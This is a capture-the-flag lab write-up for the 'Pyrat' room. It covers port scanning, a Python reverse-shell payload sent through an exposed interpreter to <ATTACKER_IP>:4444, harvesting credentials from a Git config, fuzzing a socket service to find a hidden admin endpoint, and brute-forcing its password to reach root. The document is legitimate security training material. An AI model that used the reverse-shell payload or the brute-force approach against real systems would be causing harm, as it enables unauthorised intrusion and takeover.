# Pyrat write-up

Target IP changed during resets. I use `<TARGET_IP>` in the commands below.

## 1. Overview

I started with Nmap and found SSH on port 22 and an HTTP service on port 8000. The page on port 8000 gave me a short hint, "Try a more basic connection!" I switched from the browser to Netcat. That exposed a Python interpreter. I used the interpreter to get code execution, then a reverse shell as `www-data`.

From that shell, I checked the host and found a Git repo in `/opt/dev`. The repo config held creds for the local user `think`. I used those creds to move from `www-data` to `think` and read the user flag.

For root, I kept following the repo and local clues. I found mail for `think`, saw a root process named `pyrat.py`, restored an older source file from Git, and read the old code. That code pointed me back to the live service on port 8000. I wrote a small socket fuzzer, found a hidden `admin` endpoint, then wrote a second script to test passwords one at a time. That gave me the admin password. I logged in, sent `shell`, and got root.

![Room overview](images/01_room_overview.png)

## 2. Enumeration

I began with a standard scan.

```bash
nmap -sC -sV <TARGET_IP> -oA pyrat
```

The scan showed two open ports.

```text
22/tcp    ssh
8000/tcp  http
```

The HTTP service on port 8000 identified as `SimpleHTTP/0.6 Python/3.11.2`.

![Nmap results](images/02_nmap_results.png)

When I opened the page in a browser, I got one line.

```text
Try a more basic connection!
```

The same message came back with `curl`.

```bash
curl -i http://<TARGET_IP>:8000/
```

That hint changed the path. I stopped treating port 8000 like a normal web app and connected with Netcat.

```bash
nc <TARGET_IP> 8000
```

![Browser hint](images/03_browser_hint.png)

## 3. Initial Access

Once I connected with Netcat, I tested the service like a Python prompt. A simple print worked. I also ran `help()` and `help('string')`. That showed the local Python path `/usr/lib/python3.8/string.py`. At that point, I knew I had Python code execution on the target.

![Python help output](images/04_python_help.png)

I used that interpreter to start a reverse shell back to my listener.

```python
import os
import socket
import subprocess

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("<ATTACKER_IP>", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
```

On my box, I listened with Netcat.

```bash
nc -lvnp 4444
```

That gave me a shell as `www-data`. I checked with `id` and `whoami`.

![Reverse shell](images/05_reverse_shell.png)

![www-data shell](images/06_www_data_shell.png)

From there, I checked local files and folders. 

Inside `/opt/dev/.git/config`, I found creds for the local user `think`.

```text
username = think
password = [REDACTED]
```

![Local creds in Git config](images/07_git_credentials_redacted.png)

I used those creds with `su - think` and moved into the `think` account. Then I read the user flag.

```bash
su - think
cat user.txt
```

```text
user.txt = [REDACTED]
```

![User shell and user flag](images/08_user_flag_redacted.png)

## 4. Privilege Escalation

As `think`, I kept enumerating. I checked SUID files and tried `sudo -l`. That did not move me forward. The next solid clue came from local mail.

I found mail for `think` in `/var/mail/think`. The message said a RAT from Jose's GitHub page had been installed and would be tested later. That told me the dev repo mattered.

![Mail clue](images/09_mail_clue.png)

Next, I checked running processes.

```bash
ps x
```

I saw a root owned Python process.

```text
python3 /root/pyrat.py
```

I tried to read `/root/pyrat.py`, but the file was not readable from `think`.

![Running root process](images/10_running_root_process.png)

I went back to `/opt/dev` and used Git to inspect the repo. I restored a deleted file named `pyrat.py.old`.

```bash
git status
git restore pyrat.py.old
git show
```

One commit message stood out.

```text
Added shell endpoint
```

![Git commit](images/11_git_commit_shell_endpoint.png)

![Restored source file](images/12_restore_old_source.png)

The old source showed endpoint logic and a shell function. The code checked for `some_endpoint`, then routed requests. One branch called `shell(client_socket)`. That branch used `pty.spawn("/bin/sh")`.

![Old source code](images/13_old_source_code.png)

I first tried the word `shell` against port 8000. That gave me a shell, but the shell was still `www-data`. So I kept looking for the real admin path.

To find more endpoints, I had chatGPT help me write a short Python socket fuzzer. The script sent one word per connection and printed any reply that did not match the normal Python syntax error.

The fuzzer found one result that mattered.

```text
admin -> Password:
```

![Admin endpoint found](images/14_admin_endpoint_fuzz.png)

After that, I wrote a second script for password testing. I learned the service gave me three tries, then reset the session. So I used one fresh connection per password. I also built a baseline with a known bad password and then looked for a different reply.

That script found a valid password.

```text
admin password = [REDACTED]
service reply = Welcome Admin!!! Type "shell" to begin
```

![Admin password found](images/15_admin_password_redacted.png)

With the password, I connected with Netcat and ran the full login flow.

```text
admin
[REDACTED]
shell
```

That dropped me into a root shell.

## 5. Proof of Compromise

I checked my privileges right away.

```bash
id
```

The output showed root.

```text
uid=0(root) gid=0(root) groups=0(root)
```

Then I read the root flag.

```bash
cat /root/root.txt
```

```text
root.txt = [REDACTED]
```

![Root shell and root flag](images/16_root_shell_redacted.png)

## 6. Lessons Learned

The first hint on port 8000 mattered. Netcat gave me the entry point.

The Git repo mattered twice. First, it gave me the `think` creds. Later, Git history gave me the old source file and the endpoint clue.

The three try limit mattered too. Once I saw the session reset, I changed the password script to use one fresh connection per guess. That kept the brute force simple and stable.

The clean path for this room was short once the clues lined up.

1. Connect to port 8000 with Netcat.
2. Use the Python interpreter for a reverse shell as `www-data`.
3. Pull creds from `/opt/dev/.git/config`.
4. Switch to `think`.
5. Read the mail clue and inspect the dev repo.
6. Restore `pyrat.py.old` and review the old endpoint logic.
7. Fuzz port 8000 and find `admin`.
8. Test passwords one at a time and get the admin password.
9. Send `shell` after admin login and get root.
